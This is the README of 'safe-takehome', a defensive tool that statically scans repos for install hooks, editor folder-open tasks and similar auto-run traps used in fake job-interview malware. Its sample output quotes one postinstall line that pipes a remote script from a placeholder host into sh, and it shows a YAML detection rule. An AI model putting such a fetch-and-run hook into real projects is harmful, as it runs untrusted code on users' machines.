# safe-takehome

**Scan any unfamiliar repo before you, or your AI agent, runs install.**

A recruiter sends you a "quick coding test". A stranger opens a PR. Your AI coding agent clones a repo and runs `npm install` on its own. In each case, code you have never read can run on your machine before you look at a single file: install scripts, editor tasks that run when the folder opens, git hooks, dev container commands.

`safe-takehome scan` reads the repo and flags those entry points. It never runs anything from the repo.

```
npx safe-takehome scan ./coding-challenge
```

```
HIGH    A VS Code task runs automatically when the folder is opened  [vscode-task-runs-on-folder-open]
        .vscode/tasks.json:7
        "runOn": "folderOpen"
        With runOn set to folderOpen, VS Code (and editors built on it, such as Cursor) runs the task
        as soon as you trust and open the folder, before you run anything yourself.

HIGH    An install script downloads or evaluates remote code  [npm-install-script-remote-fetch]
        package.json
        scripts.postinstall: curl -s https://example.invalid/setup.sh | sh
```

> A clean scan means no known pattern matched. It does not prove a repo is safe. See the [threat model](https://github.com/BeMyFlo/safe-takehome/blob/main/docs/threat-model.md).

## Why

Fake job interviews that ship malware inside take-home projects are a documented, ongoing campaign, often reported under the name "Contagious Interview". The same entry points work against AI coding agents, which run install and build commands in repos nobody has read.

Package scanners such as GuardDog or Socket check packages on a registry. safe-takehome checks **the repo itself**: `.vscode/tasks.json`, `.devcontainer`, git hooks, `.npmrc`, lockfile URLs, install hooks in `package.json` and `composer.json`, binaries, and setup instructions.

## Use with AI coding agents

Give your agent a rule: scan before install.

- **Claude Code:** copy [`skills/safe-takehome`](https://github.com/BeMyFlo/safe-takehome/tree/main/skills/safe-takehome) into `~/.claude/skills/` (all projects) or `.claude/skills/` (one project). Claude then runs the scan before installing or building an unfamiliar repo, and stops to show you HIGH findings.
- **Other agents:** add this line to your agent instructions (`AGENTS.md`, `.cursorrules`, etc.):
  `Before running install, build or test commands in a repo you did not write, run "npx safe-takehome scan <dir>" and stop if it exits with code 1.`

## Usage

```
safe-takehome scan [dir]            static scan, default dir "."
safe-takehome rules                 list bundled rules

  --json                            machine-readable output
  --sarif                           SARIF 2.1.0, for GitHub code scanning
  --fail-on high|medium|low|none    exit 1 at this severity or worse (default: high)
  --only id,id                      run only these rules
  --rules <dir>                     use your own folder of YAML rules
```

Exit codes: `0` nothing at or above `--fail-on`, `1` findings at or above it, `2` usage error.

Coming in v0.2: `safe-takehome install` (run the install in a disposable, offline container with decoy secrets and report what it touched) and `safe-takehome shell`.

## The rule pack

Rules are plain YAML with harmless test fixtures, published separately as [`@safe-takehome/rules`](https://www.npmjs.com/package/@safe-takehome/rules) so any scanner can use them.

```yaml
id: vscode-task-runs-on-folder-open
title: A VS Code task runs automatically when the folder is opened
severity: high
ecosystem: editor
match:
  files: [".vscode/tasks.json", "**/.vscode/tasks.json"]
  regex: '"runOn"\s*:\s*"folderOpen"'
why: >
  With runOn set to folderOpen, VS Code runs the task as soon as you open the folder.
author: "@BeMyFlo"
```

Current rules: `safe-takehome rules`, or browse [`rules/`](https://github.com/BeMyFlo/safe-takehome/tree/main/rules).

## Contributing

**Most contributions are one rule: one YAML file plus a `bad/` and a `good/` fixture.** No TypeScript needed. Start with an issue labelled [`good first issue`](https://github.com/BeMyFlo/safe-takehome/issues?q=is%3Aissue+is%3Aopen+label%3A%22good+first+issue%22), then follow [CONTRIBUTING.md](https://github.com/BeMyFlo/safe-takehome/blob/main/CONTRIBUTING.md) ([Tiếng Việt](https://github.com/BeMyFlo/safe-takehome/blob/main/CONTRIBUTING.vi.md)).

Seen a trap in the wild? [Report it](https://github.com/BeMyFlo/safe-takehome/issues/new?template=report-trap.yml), even if you cannot write the rule.

## Development

```
npm install
npm test                    # build, then run every rule against its fixtures
npm test -- --rule <id>     # one rule
npm run scan -- <dir>       # run the local CLI
```

## License

MIT
